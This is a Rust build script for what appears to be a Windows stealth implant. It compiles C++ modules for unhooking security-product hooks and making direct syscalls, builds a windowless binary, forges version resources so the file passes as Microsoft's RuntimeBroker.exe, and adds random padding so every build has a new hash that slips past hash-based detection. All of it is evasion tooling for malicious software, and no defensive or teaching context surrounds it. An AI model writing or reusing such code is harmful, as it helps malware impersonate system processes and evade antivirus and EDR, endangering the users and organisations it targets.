// build.rs - Compile native C++ stealth code, set Windows subsystem,
//            add PE resources (version info + icon), and generate random padding

fn main() {
    let target = std::env::var("TARGET").unwrap_or_default();
    
    if target.contains("windows") {
        // ═══════════════════════════════════════════════════════════════
        // 1. Compile C++ native library (unhook + direct_syscalls)
        // ═══════════════════════════════════════════════════════════════
        cc::Build::new()
            .cpp(true)
            .file("src/native/unhook.cpp")
            .file("src/native/direct_syscalls.cpp")
            .flag_if_supported("-std=c++17")
            .flag_if_supported("/std:c++17")
            .warnings(false)
            .compile("ztl_native");
        
        // For MinGW/GNU: compile the ASM syscall stubs (GAS syntax)
        if target.contains("gnu") {
            cc::Build::new()
                .file("src/native/syscalls.S")
                .compile("ztl_syscalls");
            
            // MinGW linker flag for GUI subsystem
            println!("cargo:rustc-link-arg=-Wl,--subsystem,windows");
        } else {
            // MSVC: ASM stubs are inline in the C++ (shellcode approach)
            println!("cargo:rustc-link-arg=/SUBSYSTEM:WINDOWS");
            println!("cargo:rustc-link-arg=/ENTRY:mainCRTStartup");
        }
        
        // ═══════════════════════════════════════════════════════════════
        // 2. PE Resource Spoofing (version info)
        // Makes binary look like legitimate Windows software
        // ═══════════════════════════════════════════════════════════════
        let mut res = winres::WindowsResource::new();
        res.set("OriginalFilename", "RuntimeBroker.exe");
        res.set("FileDescription", "Runtime Broker");
        res.set("ProductName", "Microsoft\u{00AE} Windows\u{00AE} Operating System");
        res.set("CompanyName", "Microsoft Corporation");
        res.set("LegalCopyright", "\u{00A9} Microsoft Corporation. All rights reserved.");
        res.set("FileVersion", "10.0.26100.1");
        res.set("ProductVersion", "10.0.26100.1");
        res.set("InternalName", "RuntimeBroker.exe");
        // Ignore errors on cross-compilation (windres may not be available)
        let _ = res.compile();
    }
    
    // ═══════════════════════════════════════════════════════════════
    // 3. Generate random padding (changes binary hash every build)
    // ═══════════════════════════════════════════════════════════════
    generate_padding();
    
    println!("cargo:rerun-if-changed=build.rs");
}

/// Generate random padding data that gets embedded in the binary.
/// Every build produces a different SHA-256 hash.
fn generate_padding() {
    use rand::Rng;
    use std::fs;
    
    let out_dir = std::env::var("OUT_DIR").unwrap();
    let mut rng = rand::thread_rng();
    
    // Generate 64KB-128KB of random padding
    let size = rng.gen_range(65536usize..131072);
    let padding: Vec<u8> = (0..size).map(|_| rng.gen()).collect();
    
    let path = format!("{}/build_padding.bin", out_dir);
    fs::write(&path, &padding).expect("Failed to write padding");
}
